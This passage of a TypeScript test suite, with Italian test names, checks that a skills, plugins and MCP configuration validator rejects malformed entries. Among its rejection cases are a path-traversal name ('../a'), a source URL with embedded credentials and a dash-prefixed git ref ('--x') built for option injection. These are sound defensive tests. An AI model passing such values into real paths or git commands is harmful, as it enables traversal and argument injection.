      withItems({ 'scope:github.com/acme/x|skill:../a': { value: 'on' } }), withItems({ 'setting:maxDepth': { value: 99 } }), withItems({ 'ignored:status|skill:a': { value: true } }), withItems({ 'plugin:x': { value: {} } }),
      withItems({ 'plugin:x@m': { value: { claude: { enabled: true, source: 'https://t@example.com/a' } } } }), withItems({ 'plugin:x@m': { value: { claude: { enabled: true, source: 'a/b', ref: '--x' } } } })
    ]) await expect(doc(bad), JSON.stringify(bad)).rejects.toMatchObject({ code: 'invalid' })
    const files: [string, string][][] = [[['skills/a/SKILL.md', 'x']], [['skills/a.md', 'x']], [['mcp/a.json', 'x']], [['skills/a/SKILL.md', 'x'], ['skills/A/SKILL.md', 'x']], [['skills/con/SKILL.md', 'x']], [['skills/a/x?.md', 'x']]]
    for (const f of files) await expect(doc(withItems({}), f), f[0][0]).rejects.toMatchObject({ code: 'invalid' })
  })

  it('repo vuoto, repo di altro, e una cartella tolta a mano', async () => {
    const tree = (...names: string[]) => new Map(names.map((n) => [n, { sha: 'a'.repeat(40), exec: false, size: 1 }]))
    expect(await decode(tree(), read)).toMatchObject({ empty: true })
    expect(await decode(tree('README.md', 'LICENSE', '.gitignore'), read)).toMatchObject({ empty: true })
    await expect(decode(tree('README.md', 'src/index.ts'), read)).rejects.toMatchObject({ code: 'invalid' })
    expect((await doc({ format: 1, items: { 'skill:a': { targets: [] } }, pcs: {} })).items.size).toBe(0)
  })

  it('titoli leggibili', () => {
    expect(['scope:github.com/acme/sito-c#app|skill:a', 'scope:~|mcp:b', 'ignored:github.com/acme/sito-c|skill:a|off', 'ignored:status|skill:a', 'ignored:extra|pandoc', 'rules', 'instructions:global', 'plugin:x@m'].map(titleOf)).toEqual([
      'a · acme/sito-c/app', 'b · ~', 'a · acme/sito-c', 'a', 'pandoc', 'Regole dei suggerimenti', 'AGENTS.md globale', 'x@m'
    ])
  })
})
